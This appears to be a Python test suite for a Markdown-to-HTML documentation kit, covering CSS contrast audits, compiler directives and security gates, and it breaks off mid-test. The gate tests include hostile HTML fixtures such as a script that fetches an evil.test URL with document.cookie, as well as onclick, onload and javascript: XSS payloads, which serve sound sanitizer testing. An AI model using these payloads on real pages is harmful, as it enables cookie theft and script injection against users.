#!/usr/bin/env python3
import argparse
import ast
import contextlib
import html.parser
import http.client
import importlib.machinery
import importlib.util
import io
import json
import os
import pathlib
import plistlib
import re
import select
import shutil
import signal
import socket
import subprocess
import sys
import tarfile
import tempfile
import threading
import time
import types
import unicodedata
import unittest
import unittest.mock
import urllib.parse
import zipfile

REPO = pathlib.Path(__file__).resolve().parent.parent
os.environ["DOCKIT_BROWSER"] = str(REPO / "tests" / "no-browser-in-tests")
DIST_NAME = re.search(r'^name = "([^"]+)"', (REPO / "pyproject.toml").read_text(encoding="utf-8"), re.M).group(1)
DOCKIT_BIN = REPO / "skills" / "doc-kit" / "scripts" / "dockit"
SRC_CSS = REPO / "src" / "kit.css"
BUILT_CSS = REPO / "doc_kit" / "assets" / "kit.css"
SRC_SAMPLE = REPO / "src" / "sample.md"


sys.path.insert(0, str(REPO))

import doc_kit.check
import doc_kit.cli
import doc_kit.confluence
import doc_kit.css
import doc_kit.dev
import doc_kit.doctor
import doc_kit.interactive
import doc_kit.markdown
import doc_kit.page
import doc_kit.paths
import doc_kit.pdf
import doc_kit.studio
import doc_kit.text
import doc_kit.version


def run_cli(*args: str) -> subprocess.CompletedProcess:
    return subprocess.run(
        [sys.executable, str(DOCKIT_BIN), *args],
        cwd=str(REPO),
        capture_output=True,
        text=True,
    )


class TestDesignSystem(unittest.TestCase):
    def test_built_css_matches_src(self):
        expected = doc_kit.css.minify_css(SRC_CSS.read_text(encoding="utf-8")) + "\n"
        actual = BUILT_CSS.read_text(encoding="utf-8")
        self.assertEqual(actual, expected, "doc_kit/assets/kit.css is behind src/kit.css — run dockit minify")

    def test_zero_purple_and_zero_framework_bloat(self):
        css = BUILT_CSS.read_text(encoding="utf-8")
        self.assertNotIn("daisyui", css.lower())
        self.assertNotIn("tailwindcss", css.lower())
        self.assertEqual(doc_kit.css.purple_colors(css), [])
        self.assertEqual(doc_kit.css.purple_colors(SRC_CSS.read_text(encoding="utf-8")), [])
        self.assertLess(len(css.encode("utf-8")), 45 * 1024, "kit.css should remain lightweight (< 45 KB)")

    def test_wcag_aa_contrast_all_pairs(self):
        css = SRC_CSS.read_text(encoding="utf-8")
        no_print = re.sub(r"@media\s+print\s*\{[\s\S]*\}\s*$", "", css)
        required_tokens = {
            "--bg-canvas",
            "--bg-surface",
            "--bg-elevated",
            "--bg-subtle",
            "--ink-primary",
            "--ink-body",
            "--ink-secondary",
            "--ink-muted",
            "--accent",
            "--accent-ink",
            "--status-analogy",
        }
        dark_m = re.search(r":root\s*\{([^}]+)\}", no_print)
        light_m = re.search(r':root\[data-theme=["\']?light["\']?\]\s*\{([^}]+)\}', no_print)
        self.assertIsNotNone(dark_m, "missing :root dark theme block in src/kit.css")
        self.assertIsNotNone(light_m, "missing :root[data-theme='light'] block in src/kit.css")
        dark_tokens = dict(re.findall(r"(--[a-z0-9-]+)\s*:\s*(#[0-9a-fA-F]{3,6})\b", dark_m.group(1)))
        light_tokens = dict(re.findall(r"(--[a-z0-9-]+)\s*:\s*(#[0-9a-fA-F]{3,6})\b", light_m.group(1)))
        self.assertEqual(required_tokens - set(dark_tokens), set(), "missing required dark WCAG tokens in src/kit.css")
        self.assertEqual(required_tokens - set(light_tokens), set(), "missing required light WCAG tokens in src/kit.css")

        errors = doc_kit.css.audit_wcag_css(css)
        self.assertEqual(errors, [], f"WCAG AA contrast errors: {errors}")

        built = BUILT_CSS.read_text(encoding="utf-8")
        light_at = built.index(":root[data-theme")
        print_at = built.index("@media print")
        low_contrast_cases_on_dark_light_and_print = [
            ("dark", built.replace("--ink-primary:#f4f6f9", "--ink-primary:#555555", 1), "[dark]: --ink-primary"),
            ("light", built[:light_at] + built[light_at:].replace("--ink-muted:", "--ink-muted:#aaaaaa;--x:", 1), "[light]: --ink-muted"),
            (
                "status",
                built[:light_at] + built[light_at:].replace("--status-warn:#9a5b00", "--status-warn:#c08a30", 1),
                "[light]: --status-warn",
            ),
            ("hover", built.replace("--accent-hover:#96caff", "--accent-hover:#3a4a60", 1), "[dark]: --accent-hover"),
            ("print", built[:print_at] + built[print_at:].replace("--ink-muted:", "--ink-muted:#bbbbbb;--x:", 1), "[print]: --ink-muted"),
        ]
        for label, low_contrast_css, failing_token in low_contrast_cases_on_dark_light_and_print:
            errs = doc_kit.css.audit_wcag_css(low_contrast_css)
            self.assertTrue(errs, label)
            for err in errs:
                self.assertRegex(err, rf"WCAG AA+ contrast failure {re.escape(failing_token)}")

        self.assertIn("WCAG audit: no :root dark theme tokens found", doc_kit.css.audit_wcag_css(""))
        no_light = re.sub(r":root\[data-theme=[^{]*\{[^}]*\}", "", built)
        self.assertIn("WCAG audit: no :root[data-theme=light] theme tokens found", doc_kit.css.audit_wcag_css(no_light))
        rgb = built.replace("--ink-body:#dde1e8", "--ink-body:rgb(221,225,232)", 1)
        self.assertEqual(doc_kit.css.audit_wcag_css(rgb), ["WCAG audit [dark]: --ink-body is missing or not a #rgb / #rrggbb color"])

    def test_purple_is_found_in_any_css_colour_spelling_and_neutrals_blues_and_selectors_are_not_issue_122(self):
        purple = [
            "rebeccapurple",
            "Purple",
            "violet",
            "#605dff",
            "#663399",
            "#639",
            "#663399cc",
            "rgb(102, 51, 153)",
            "rgba(102 51 153 / 50%)",
            "hsl(270 50% 40%)",
            "oklch(58% 0.233 277.117)",
        ]
        for color in purple:
            self.assertEqual(doc_kit.css.purple_colors(f".x {{ color: {color}; }}"), [color], color)
        not_purple = [
            "#6eb4ff",
            "#0f5cc0",
            "#0000ff",
            "royalblue",
            "midnightblue",
            "#202328",
            "lavender",
            "deeppink",
            "#b42318",
            "transparent",
        ]
        for color in not_purple:
            self.assertEqual(doc_kit.css.purple_colors(f".x {{ color: {color}; }}"), [], color)
        self.assertEqual(doc_kit.css.purple_colors("#bad, .purple, #add:hover { color: #111214; animation: fade 1s; } /* purple */"), [])

    def test_the_page_check_refuses_purple_in_author_styles_but_not_the_kit_issue_122(self):
        kit = BUILT_CSS.read_text(encoding="utf-8").strip()
        comp = doc_kit.markdown.MarkdownCompiler(REPO / "tests" / "spec")
        _meta, body = comp.compile((REPO / "tests" / "spec" / "25-language-and-frontmatter.md").read_text(encoding="utf-8"))
        page = doc_kit.page.assemble_document(title="Purple", lang="en", body_html=body, kit_css=kit)
        problems = doc_kit.check.check_page_html(page, expected_kit=kit)
        self.assertEqual([p for p in problems if "purple" in p], ["purple colour in <style> (keep to the neutral palette): rebeccapurple"])
        neutral = doc_kit.page.assemble_document(
            title="Neutral", lang="en", body_html=body.replace("rebeccapurple", "#202328"), kit_css=kit
        )
        self.assertEqual(doc_kit.check.check_page_html(neutral, expected_kit=kit), [])

    def test_wcag_audit_composites_translucent_backgrounds_on_every_surface_issue_122(self):
        built = BUILT_CSS.read_text(encoding="utf-8")
        self.assertEqual(doc_kit.css.audit_wcag_css(built), [])
        light_at = built.index(":root[data-theme")
        print_at = built.index("@media print")
        glaring_dark_highlight = built.replace("--mark-bg:rgba(240,180,90,0.16)", "--mark-bg:rgba(240,180,90,.9)", 1)
        errs = doc_kit.css.audit_wcag_css(glaring_dark_highlight)
        self.assertTrue(errs)
        for err in errs:
            self.assertRegex(
                err,
                r"^WCAG AAA contrast failure \[dark\]: --ink-primary \(#[0-9a-f]+\) on --mark-bg over --bg-[a-z]+ = [0-9.]+:1 \(< 7:1\)$",
            )
        strong_light_tab = (
            built[:light_at]
            + built[light_at:print_at].replace("--accent-surface:rgba(15,92,192,0.1)", "--accent-surface:rgba(15,92,192,.7)", 1)
            + built[print_at:]
        )
        errs = doc_kit.css.audit_wcag_css(strong_light_tab)
        self.assertTrue(errs)
        self.assertTrue(
            any(err.startswith("WCAG AA contrast failure [light]: --accent (") and "on --accent-surface over" in err for err in errs), errs
        )
        no_highlight = built.replace("--mark-bg:rgba(240,180,90,0.16);", "", 1)
        self.assertIn("WCAG audit [dark]: --mark-bg is missing or not an rgba() color", doc_kit.css.audit_wcag_css(no_highlight))

    def test_every_kit_css_hook_is_one_something_emits(self):
        css = re.sub(r"/\*[\s\S]*?\*/", "", SRC_CSS.read_text(encoding="utf-8"))
        producers = [
            *sorted((REPO / "doc_kit").glob("*.py")),
            REPO / "doc_kit" / "assets" / "enhance.js",
            *sorted((REPO / "doc_kit" / "studio" / "js").glob("*.js")),
            REPO / "doc_kit" / "studio" / "index.html",
            REPO / "src" / "sample.md",
            *sorted(REPO.glob("showcase/*.md")),
            *sorted(REPO.glob("docs/*.md")),
        ]
        text = "\n".join(p.read_text(encoding="utf-8") for p in producers)
        class_prefixes_completed_by_a_variant_name = set(re.findall(r"\b(dk-[\w-]+-)(?:\{|\$\{)", text))

        def emitted(name: str) -> bool:
            return bool(re.search(re.escape(name) + r"(?![\w-])", text)) or any(
                name.startswith(prefix) for prefix in class_prefixes_completed_by_a_variant_name
            )

        hooks = set(re.findall(r"\.(dk-[\w-]+)", css)) | set(re.findall(r"\[(data-[\w-]+)", css))
        hooks |= set(re.findall(r"var\((--[\w-]+)", css)) - set(re.findall(r"(--[\w-]+)\s*:", css))
        self.assertEqual(sorted(h for h in hooks if not emitted(h)), [], "src/kit.css styles hooks nothing emits")
        self.assertNotRegex(css, r"\.is-active\b", "the current tab is marked with aria-current")
        reader_font_scales = re.findall(r':root\[data-scale="(?:lg|xl)"\]\s*\{[^}]*font-size:\s*([0-9.]+%)', css)
        self.assertEqual(reader_font_scales, ["112.5%", "125%"], "the reader font scales are 100% / 112.5% / 125%")

    def test_python_keeps_no_leftovers_of_removed_features_issue_50(self):
        pkg = "\n".join(p.read_text(encoding="utf-8") for p in sorted((REPO / "doc_kit").glob("*.py")))
        self.assertNotIn('<span class="dk-balloon"', pkg, "reading time no longer strips a balloon span nothing emits")
        self.assertNotIn("unsupported format", pkg, "export has no branch argparse makes unreachable")
        self.assertNotIn("gloss_entries", pkg)
        self.assertNotRegex(pkg, r"JS \(~[0-9.]+ KB", "the page script's size is not claimed in a stale note")
        self.assertEqual(doc_kit.text.estimate_reading_minutes("word " * 440), 2)

    def test_os_light_scheme_without_a_reader_choice_reuses_the_light_block_word_for_word_and_is_audited_issue_92(self):
        css = SRC_CSS.read_text(encoding="utf-8")
        screen = css[: css.index("@media print")]
        light = re.search(r':root\[data-theme="light"\]\s*\{([^}]+)\}', screen)
        os_light = re.search(r"@media \(prefers-color-scheme: light\) \{\s*:root:not\(\[data-theme\]\) \{([^}]+)\}\s*\}", screen)
        self.assertIsNotNone(light)
        self.assertIsNotNone(os_light, "src/kit.css needs @media (prefers-color-scheme: light) { :root:not([data-theme]) {...} }")
        self.assertEqual(os_light.group(1).split(), light.group(1).split())
        self.assertIn("color-scheme: light", os_light.group(1))
        built = BUILT_CSS.read_text(encoding="utf-8")
        self.assertEqual(doc_kit.css.audit_wcag_css(built), [])
        os_at = built.index("@media (prefers-color-scheme:light)")
        bad = built[:os_at] + built[os_at:].replace("--ink-muted:", "--ink-muted:#bbbbbb;--x:", 1)
        errs = doc_kit.css.audit_wcag_css(bad)
        self.assertTrue(errs)
        for err in errs:
            self.assertIn("WCAG AA contrast failure [light (OS)]: --ink-muted", err)
        gone = built[:os_at] + built[os_at:].replace(":root:not([data-theme])", ":root:not([data-x])", 1)
        self.assertIn(
            "WCAG audit: no light theme for prefers-color-scheme: light (:root:not([data-theme]))", doc_kit.css.audit_wcag_css(gone)
        )

    def test_spacing_tokens_are_multiples_of_4px_in_rem(self):
        css = SRC_CSS.read_text(encoding="utf-8")
        tokens = re.findall(r"(--s-\d+)\s*:\s*([0-9.]+)rem", css)
        self.assertGreaterEqual(len(tokens), 8)
        for name, val in tokens:
            px = float(val) * 16.0
            self.assertAlmostEqual(px % 4.0, 0.0, msg=f"{name} ({val}rem = {px}px) is not a multiple of 4px")

    def test_typography_optical_and_motion_rules(self):
        css = SRC_CSS.read_text(encoding="utf-8")
        t_fast = re.search(r"--t-fast\s*:\s*(\d+)ms", css)
        self.assertIsNotNone(t_fast, "missing --t-fast motion token")
        self.assertGreater(int(t_fast.group(1)), 0)
        self.assertLessEqual(int(t_fast.group(1)), 300)
        self.assertRegex(css, r"@media\s*\(\s*prefers-reduced-motion\s*:\s*reduce\s*\)")
        h1_block = re.search(r"\.dk-header h1,\s*\.dk-main h1\s*\{([^}]+)\}", css)
        self.assertIsNotNone(h1_block, "missing .dk-header h1, .dk-main h1 rule in src/kit.css")
        self.assertRegex(h1_block.group(1), r"margin-inline-start\s*:\s*-[0-9.]+em", "optical h1 alignment")
        self.assertIn('font-feature-settings: "palt" 1', css)
        code_block = re.search(r"\.dk-main code\s*\{([^}]+)\}", css)
        self.assertIsNotNone(code_block)
        self.assertNotIn("var(--accent)", code_block.group(1), "inline code must not use --accent")

    def test_minifier_preserves_critical_selectors(self):
        css = BUILT_CSS.read_text(encoding="utf-8")
        self.assertIn(".dk-main :is(h2,h3):hover", css)
        self.assertIn(".dk-main a:not(.dk-btn,.dk-tab,.dk-card,.dk-anchor)", css)
        self.assertIn(".dk-main h3:not(.dk-card-title)", css, "card titles must not inherit the h3 top margin")
        self.assertNotIn("order:-1", css, "the mobile TOC must follow the header")
        self.assertIn('"header" "toc" "main"', css)


class TestCompilerAndGates(unittest.TestCase):
    def test_sample_passes_check_cli(self):
        with tempfile.TemporaryDirectory() as td:
            out_html = pathlib.Path(td) / "sample.html"
            r_build = run_cli("html", str(SRC_SAMPLE), "-o", str(out_html))
            self.assertEqual(r_build.returncode, 0, r_build.stderr)
            r_check = run_cli("check", str(out_html))
            self.assertEqual(r_check.returncode, 0, r_check.stderr)

    def test_language_detection_ignores_html_code_markdown_fences_and_inline_code_issue_59(self):
        self.assertFalse(doc_kit.text.is_japanese("<p>English prose</p><pre><code>日本語コード</code></pre>"))
        self.assertTrue(doc_kit.text.is_japanese("<p>Settings を開いて Model を選びます。</p>"))
        self.assertFalse(doc_kit.text.is_japanese("English prose.\n\n```text\n日本語のコードブロックです日本語のコードブロックです\n```\n"))
        self.assertFalse(doc_kit.text.is_japanese("Run `日本語のコマンド名です日本語のコマンド名です` now."))
        self.assertTrue(doc_kit.text.is_japanese("設定を開きます。\n\n```sh\nexport MODEL=default\n```\n"))

    def test_directives_and_views(self):
        md = """---
badge: manual
lead: Fast test manual.
---

# Tool Manual

:::home
:::cards 2
### [Adjust Speed](#speed)

Change timing quickly.
:::
:::

:::view speed
## Adjust Speed

:::how
[Settings]{.badge} Set `speed` to `fast`
:::

:::ba Slow | Fast
Old way

---

New way with [[⌘]] [[K]] and [tip]{tip="Helpful explanation"}
:::
:::
"""
        with tempfile.TemporaryDirectory() as td:
            src = pathlib.Path(td) / "manual.md"
            out = pathlib.Path(td) / "manual.html"
            src.write_text(md, encoding="utf-8")
            r = run_cli("html", str(src), "-o", str(out))
            self.assertEqual(r.returncode, 0, r.stderr)
            built = out.read_text(encoding="utf-8")
            self.assertIn('<html lang="en">', built)
            self.assertIn('class="dk-tabs"', built)
            self.assertIn('href="#speed"', built)
            self.assertIn('class="dk-btn dk-btn-ghost"', built)
            self.assertIn('<kbd class="dk-kbd">⌘</kbd>', built)
            self.assertIn('class="dk-help"', built)
            self.assertIn("Helpful explanation", built)

    def test_universal_readability_glossary_ruby_mark_dash_tldr_steps(self):
        md = """# Universal Doc

:::tldr 3行まとめ
- ==結論==を先に示します。
:::

## Section 1

{錯視|さくし} と WCAG AA について --- 4--8px の範囲で説明します。2回目の WCAG AA はうるさくしない。

## Section 2

別セクションで WCAG AA が出たら再度 `?` バルーンが付きます。

:::steps
1. First step
2. Second step
:::

:::glossary
- WCAG AA: 4.5:1 以上のコントラスト基準。
:::
"""
        with tempfile.TemporaryDirectory() as td:
            src = pathlib.Path(td) / "u.md"
            out = pathlib.Path(td) / "u.html"
            src.write_text(md, encoding="utf-8")
            r = run_cli("html", str(src), "-o", str(out))
            self.assertEqual(r.returncode, 0, r.stderr)
            built = out.read_text(encoding="utf-8")
            self.assertIn('<section class="dk-tldr"', built)
            self.assertIn('<mark class="dk-mark">結論</mark>', built)
            self.assertIn("<ruby>錯視<rp>(</rp><rt>さくし</rt><rp>)</rp></ruby>", built)
            self.assertIn('<span class="dk-dash" aria-hidden="true">—</span>', built)
            self.assertIn("4–8px", built)
            self.assertIn('<ol class="dk-steps">', built)
            self.assertIn('<dl class="dk-glossary">', built)
            self.assertIn('class="dk-progress"', built)
            self.assertIn('data-set-scale="xl"', built)
            self.assertIn("data-toggle-theme", built)
            self.assertIn("data-speak-page", built)
            self.assertIn("data-speak-section", built)
            self.assertNotIn('data-set-depth="simple"', built, "without :::deep blocks there is no depth toggle")
            first_glossary_use_in_each_of_two_sections = 2
            self.assertEqual(built.count('class="dk-help"'), first_glossary_use_in_each_of_two_sections)

    def test_analogy_deep_toggle_and_depth_frontmatter(self):
        md = """---
depth: simple
---

# Layered Guide

## Overview

:::analogy Everyday example
Like organizing a desk.
:::

:::simple Plain summary
Short explanation for beginners.
:::

:::deep Under the hood
Complex binary format internals.
:::
"""
        with tempfile.TemporaryDirectory() as td:
            src = pathlib.Path(td) / "d.md"
            out = pathlib.Path(td) / "d.html"
            src.write_text(md, encoding="utf-8")
            r = run_cli("html", str(src), "-o", str(out))
            self.assertEqual(r.returncode, 0, r.stderr)
            built = out.read_text(encoding="utf-8")
            self.assertIn('<html lang="en" data-depth="simple">', built)
            self.assertIn('class="dk-analogy"', built)
            self.assertIn('class="dk-simple"', built)
            self.assertIn('class="dk-deep"', built)
            self.assertIn('data-set-depth="simple"', built)
            self.assertIn("data-deep-peek", built)
            self.assertIn("data-mins-simple=", built)

    def test_prose_table_assigns_fill_column_and_allows_wrapping(self):
        md = """# Table Test

| 設定（画面の表示） | 使う Role | 中身 | 既定 |
| --- | --- | --- | --- |
| Input | input | 入力クリップの種類を判定し、コード・ベース・メロディを自動で切り替える非常に詳しい説明文が入ります。 | auto |
| Mode | input | 弾いた和音を積み直すかそのままの高さで使うかを選ぶ詳しい説明文が入ります。 | revoice |
| Cands の右の ms（Live のパラメータ名は Window） | input | 少しズレて弾いた音を同じ和音としてまとめる許容幅の詳しい説明文です。 | 40 |
"""
        with tempfile.TemporaryDirectory() as td:
            src = pathlib.Path(td) / "t.md"
            out = pathlib.Path(td) / "t.html"
            src.write_text(md, encoding="utf-8")
            r = run_cli("html", str(src), "-o", str(out))
            self.assertEqual(r.returncode, 0, r.stderr)
            built = out.read_text(encoding="utf-8")
            self.assertIn('class="dk-table-prose"', built)
            self.assertIn('<col class="dk-col-fill">', built)
            css = BUILT_CSS.read_text(encoding="utf-8")
            self.assertNotIn(
                "tbody th{font-weight:600;color:var(--ink-primary);white-space:nowrap",
                css,
                "row headers wrap instead of crushing prose cells",
            )

    def test_new_command_en_and_ja_build_cleanly(self):
        with tempfile.TemporaryDirectory() as td:
            en_md = pathlib.Path(td) / "en.md"
            ja_md = pathlib.Path(td) / "ja.md"
            for path, lang in ((en_md, "en_US.UTF-8"), (ja_md, "ja_JP.UTF-8")):
                env = {k: v for k, v in os.environ.items() if k not in ("LC_ALL", "LC_MESSAGES")}
                r = subprocess.run(
                    [sys.executable, str(DOCKIT_BIN), "new", str(path)], capture_output=True, text=True, env={**env, "LANG": lang}
                )
                self.assertEqual(r.returncode, 0, r.stderr)
            self.assertEqual(run_cli("html", str(en_md), "-o", str(pathlib.Path(td) / "en.html")).returncode, 0)
            self.assertEqual(run_cli("html", str(ja_md), "-o", str(pathlib.Path(td) / "ja.html")).returncode, 0)
            self.assertIn('<html lang="en">', (pathlib.Path(td) / "en.html").read_text(encoding="utf-8"))
            self.assertIn('<html lang="ja">', (pathlib.Path(td) / "ja.html").read_text(encoding="utf-8"))

    def test_v23_search_aliases_picker_filters_and_shared_balloon(self):
        md = """# Interactive Manual

## First Section

Using 光学揃え and Optical Alignment here.

:::picker Choose Goal
### Beginner
Start with simple mode.

### Advanced
Open deep blocks.
:::

## Second Section

:::cards 2 filter
### Card A [Basic]
First card.

### Card B [Pro]
Second card.
:::

:::glossary
- Optical Alignment | 光学揃え: Balance for the human eye.
:::
"""
        with tempfile.TemporaryDirectory() as td:
            src = pathlib.Path(td) / "v23.md"
            out = pathlib.Path(td) / "v23.html"
            src.write_text(md, encoding="utf-8")
            r = run_cli("html", str(src), "-o", str(out))
            self.assertEqual(r.returncode, 0, r.stderr)
            built = out.read_text(encoding="utf-8")
            self.assertIn('id="dk-search"', built)
            self.assertIn('id="dk-balloon"', built)
            self.assertIn('id="dk-drawer"', built)
            self.assertIn("data-open-glossary", built)
            self.assertIn('id="dk-data"', built)
            self.assertIn('id="glossary-optical-alignment"', built)
            self.assertIn('class="dk-sec-num"', built)
            self.assertIn("data-picker", built)
            self.assertIn('data-filter="Basic"', built)
            self.assertIn('data-filter="Pro"', built)
            self.assertEqual(
                built.count('data-term="glossary-optical-alignment"'), 1, "alias and canonical term share one glossary id, linked once"
            )

    def test_book_mode_rewrites_links_and_adds_nav(self):
        with tempfile.TemporaryDirectory() as td:
            p = pathlib.Path(td)
            (p / "README.md").write_text("# Book\n\nSee [Chapter 1](01-start.md).\n", encoding="utf-8")
            (p / "01-start.md").write_text("# Chapter 1\n\nHello world.\n", encoding="utf-8")
            dist = p / "dist"
            r = run_cli("html", str(p / "README.md"), str(p / "01-start.md"), "-o", str(dist))
            self.assertEqual(r.returncode, 0, r.stderr)
            idx = (dist / "index.html").read_text(encoding="utf-8")
            ch1 = (dist / "01-start.html").read_text(encoding="utf-8")
            self.assertIn('href="01-start.html"', idx)
            self.assertIn('class="dk-book dk-book-top"', ch1)
            self.assertIn('class="dk-book dk-book-bottom"', ch1)
            self.assertIn("← Book", ch1)

    def test_single_build_into_another_directory_links_sibling_markdown_as_html(self):
        with tempfile.TemporaryDirectory() as td:
            p = pathlib.Path(td)
            (p / "a.md").write_text("# A\n\n[B](b.md) [C](c.md#part) [Gone](z.md) [Home](README.md) [Up](../b.md)\n", encoding="utf-8")
            for name in ("b.md", "c.md", "README.md"):
                (p / name).write_text(f"# {name}\n", encoding="utf-8")
            r = run_cli("html", str(p / "a.md"), "-o", str(p / "site" / "a.html"))
            self.assertEqual(r.returncode, 0, r.stderr)
            built = (p / "site" / "a.html").read_text(encoding="utf-8")
            for href in ("b.html", "c.html#part", "z.md", "index.html", "../b.md"):
                self.assertIn(f'href="{href}"', built, "a sibling .md becomes its page; anything else is left alone")
            r = run_cli("html", str(p / "a.md"), "-o", str(p / "a.html"))
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertIn('href="b.md"', (p / "a.html").read_text(encoding="utf-8"), "next to its source, a .md link still opens the .md")

    def test_no_table_row_in_the_repository_docs_splits_into_more_cells_than_its_header(self):
        docs = [*REPO.glob("docs/*.md"), *REPO.glob("showcase/*.md"), SRC_SAMPLE, REPO / "README.md", REPO / "README.ja.md"]
        split = []
        for doc in docs:
            body = doc_kit.markdown.MarkdownCompiler(doc.parent).compile(doc.read_text(encoding="utf-8"))[1]
            for table in re.findall(r"<table\b.*?</table>", body, re.S):
                header = len(re.findall(r"<th\b", table.split("</thead>")[0]))
                rows = re.findall(r"<tr>.*?</tr>", table.split("</thead>")[-1], re.S)
                split += [f"{doc.name}: {row[:120]}" for row in rows if len(re.findall(r"<t[hd]\b", row)) > header]
        self.assertEqual(split, [], "a | inside a cell, even in backticks, splits the row: write it as \\|")

    def test_site_link_check_finds_relative_links_with_no_target(self):
        script = REPO / "scripts" / "check-site-links.py"
        with tempfile.TemporaryDirectory() as td:
            site = pathlib.Path(td)
            (site / "sub").mkdir()
            (site / "index.html").write_text(
                '<a href="sub/page.html#top">ok</a><a href="https://example.com/x.md">ext</a><a href="#here">frag</a>'
                '<img src="data:image/png;base64,AA"><script>const t = `<a href="${u}">`;</script>',
                encoding="utf-8",
            )
            (site / "sub" / "page.html").write_text('<a href="../index.html">up</a>', encoding="utf-8")
            ok = subprocess.run([sys.executable, str(script), str(site)], capture_output=True, text=True)
            self.assertEqual(ok.returncode, 0, ok.stdout + ok.stderr)
            (site / "sub" / "page.html").write_text('<a href="../index.html">up</a><a href="syntax.en.md">EN</a>', encoding="utf-8")
            bad = subprocess.run([sys.executable, str(script), str(site)], capture_output=True, text=True)
            self.assertEqual(bad.returncode, 1, bad.stdout + bad.stderr)
            self.assertIn("syntax.en.md", bad.stderr)
        make = (REPO / "Makefile").read_text(encoding="utf-8")
        self.assertRegex(
            make, r"(?m)^site:[^\n]*\n(?:\t[^\n]*\n)*?\t[^\n]*scripts/check-site-links\.py _site$", "make site checks _site's links"
        )

    def test_asset_inlining_svg_and_png(self):
        with tempfile.TemporaryDirectory() as td:
            p = pathlib.Path(td)
            (p / "diag.svg").write_text('<svg viewBox="0 0 10 10"><rect width="10" height="10"/></svg>', encoding="utf-8")
            minimal_png_header = b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR"
            (p / "dot.png").write_bytes(minimal_png_header)
            (p / "doc.md").write_text("# Assets\n\n![Diagram](diag.svg)\n\n![Dot](dot.png)\n", encoding="utf-8")
            out = p / "doc.html"
            r = run_cli("html", str(p / "doc.md"), "-o", str(out))
            self.assertEqual(r.returncode, 0, r.stderr)
            built = out.read_text(encoding="utf-8")
            self.assertIn("<svg viewBox=", built)
            self.assertIn("data:image/png;base64,", built)

    def test_security_and_consistency_gates_refuse_bad_pages(self):
        kit = BUILT_CSS.read_text(encoding="utf-8").strip()

        def wrap_body(body: str) -> str:
            return doc_kit.page.assemble_document(title="T", lang="en", body_html=body, kit_css=kit, enable_toc=False)

        gate_cases = [
            ("inline_style", wrap_body('<p style="color:red">bad</p>'), kit, "inline style= forbidden", "<p style=>"),
            (
                "external_img",
                wrap_body('<img src="https://evil.test/x.png" alt="x">'),
                kit,
                "external fetch forbidden",
                "<img src>",
            ),
            ("iframe_tag", wrap_body('<iframe srcdoc="x"></iframe>'), kit, "external fetch forbidden", "<iframe>"),
            ("broken_anchor", wrap_body('<a href="#nonexistent">broken</a>'), kit, "broken internal link #nonexistent", ""),
            (
                "card_view_mismatch",
                wrap_body(
                    '<a class="dk-card" href="#v"><h3 class="dk-card-title">Card A</h3></a>'
                    '<section class="dk-view" id="v"><h2>View B</h2></section>'
                ),
                kit,
                "card heading 'Card A' != view #v heading 'View B'",
                "",
            ),
            ("missing_kit", "<!doctype html><html><body><h1>No Kit</h1></body></html>", kit, "missing <style data-doc-kit>", ""),
            ("outdated_kit", wrap_body("<p>ok</p>"), kit + "/*newer*/", "kit.css is outdated", ""),
            (
                "style_import",
                wrap_body('<style>@import "https://evil.test/a.css";</style>'),
                kit,
                "external @import in <style>",
                "",
            ),
            (
                "style_url",
                wrap_body("<style>body{background:url(https://evil.test/bg.png)}</style>"),
                kit,
                "external url(https://evil.test/bg.png) in <style>",
                "",
            ),
            ("event_handler", wrap_body('<p onclick="alert(1)">x</p>'), kit, "script-capable markup forbidden", "<p onclick=>"),
            ("svg_onload", wrap_body("<svg onload=alert(1)></svg>"), kit, "script-capable markup forbidden", "<svg onload=>"),
            (
                "script_url",
                wrap_body('<a href=" jav&#x61;script:alert(1)">x</a>'),
                kit,
                "script-capable markup forbidden",
                "<a href=javascript:>",
            ),
            ("form_action", wrap_body('<form action="javascript:x"></form>'), kit, "script-capable markup forbidden", "<form action="),
            ("svg_image", wrap_body('<svg><image href="https://evil.test/x.png"/></svg>'), kit, "external fetch forbidden", "<image href>"),
            (
                "svg_use",
                wrap_body('<svg><use xlink:href="https://evil.test/s.svg#a"/></svg>'),
                kit,
                "external fetch forbidden",
                "<use xlink:href>",
            ),
            ("ping", wrap_body('<a href="#x" id="x" ping="https://evil.test/p">x</a>'), kit, "external fetch forbidden", "<a ping>"),
            ("form_post", wrap_body('<form action="https://evil.test/f"></form>'), kit, "external fetch forbidden", "<form action>"),
            (
                "fig_style_url",
                wrap_body('<figure class="dk-fig"><div style="background:url(https://evil.test/b.png)"></div></figure>'),
                kit,
                "external fetch forbidden",
                "<div style=url()>",
            ),
            (
                "script_fetch",
                wrap_body("<script>fetch('https://evil.test/'+document.cookie)</script>"),
                kit,
                "network call in <script>",
                "",
            ),
        ]
        for label, html_doc, exp_kit, must_have, detail in gate_cases:
            probs = doc_kit.check.check_page_html(html_doc, expected_kit=exp_kit)
            self.assertEqual(len(probs), 1, f"{label}: expected exactly 1 problem, got {probs!r}")
            self.assertIn(must_have, probs[0], f"{label}: unexpected message {probs[0]!r}")
            if detail:
                self.assertIn(detail, probs[0], f"{label}: missing detail {detail!r} in {probs[0]!r}")

        figure_with_its_own_inline_style = wrap_body('<figure class="dk-fig"><svg><rect style="fill:red"/></svg></figure>')
        self.assertEqual(doc_kit.check.check_page_html(figure_with_its_own_inline_style, expected_kit=kit), [])

    def test_generated_html_has_no_markup_injection_paths(self):
        md = (
            "# Paths\n\n"
            "![<img src=x onerror=alert(1)>](data:image/png;base64,iVBORw0KGgo=)\n\n"
            '<div onclick="alert(1)">Click</div>\n\n'
            "<section>\n<script>alert(1)</script>\n</section>\n\n"
            '<div class="ok">Safe <b>raw</b> HTML stays markup.</div>\n\n'
            'Inline <span onmouseover="alert(1)">hover</span>, <svg/onload=alert(1)></svg> and <kbd>K</kbd>.\n\n'
            "![logo](logo.svg)\n\n"
            "![clean](clean.svg)\n\n"
            ":::glossary\n"
            "- Payload: <!-- <script> breaks pages that stop at the first `<`\n"
            ":::\n\n"
            '[Tip]{tip="<!--<script>"} and Payload.\n'
        )
        with tempfile.TemporaryDirectory() as td:
            root = pathlib.Path(td)
            (root / "logo.svg").write_text('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"><script>alert(2)</script></svg>')
            (root / "clean.svg").write_text('<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 1 1"><rect width="1" height="1"/></svg>')
            src = root / "paths.md"
            src.write_text(md, encoding="utf-8")
            kit = BUILT_CSS.read_text(encoding="utf-8").strip()
